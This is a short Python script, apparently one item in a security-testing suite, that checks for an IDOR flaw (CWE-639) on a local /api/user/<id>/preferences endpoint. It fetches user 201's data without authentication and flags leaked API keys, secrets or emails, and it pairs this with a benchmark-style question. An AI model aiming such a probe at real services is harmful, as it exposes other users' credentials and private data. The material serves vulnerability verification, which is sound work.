"""v08_idor_preferences.py — IDOR on /api/user/<id>/preferences (real user id 201)."""
import requests
from common import run

B = "http://localhost:8000"
UID = 201


def verify():
    url = f"{B}/api/user/{UID}/preferences"
    try:
        r = requests.get(url, timeout=10)
    except requests.RequestException as e:
        return "INCONCLUSIVE", {"request": f"GET {url}", "error": str(e)}
    body = r.text or ""
    low = body.lower()
    hit = next((m for m in ("api_key", "secret", "email") if m in low), None)
    if r.status_code == 200 and hit:
        return "CONFIRMED", {"request": f"GET {url}", "status": r.status_code, "proof": body[:200]}
    v = "REFUTED" if r.status_code in (200, 401, 403, 404) else "INCONCLUSIVE"
    return v, {"request": f"GET {url}", "status": r.status_code, "proof": body[:200]}


run({
    "name": "IDOR (Preferences)",
    "cwe": "CWE-639",
    "owasp": "A01 Broken Access Control",
    "endpoint": "GET /api/user/<id>/preferences",
    "question": ("A web app endpoint GET /api/user/<id>/preferences returns a user's private "
                 "data (email, API key) with no authentication, where <id> is a number in the "
                 "URL. Does this likely have an IDOR vulnerability?"),
    "verify": verify,
})
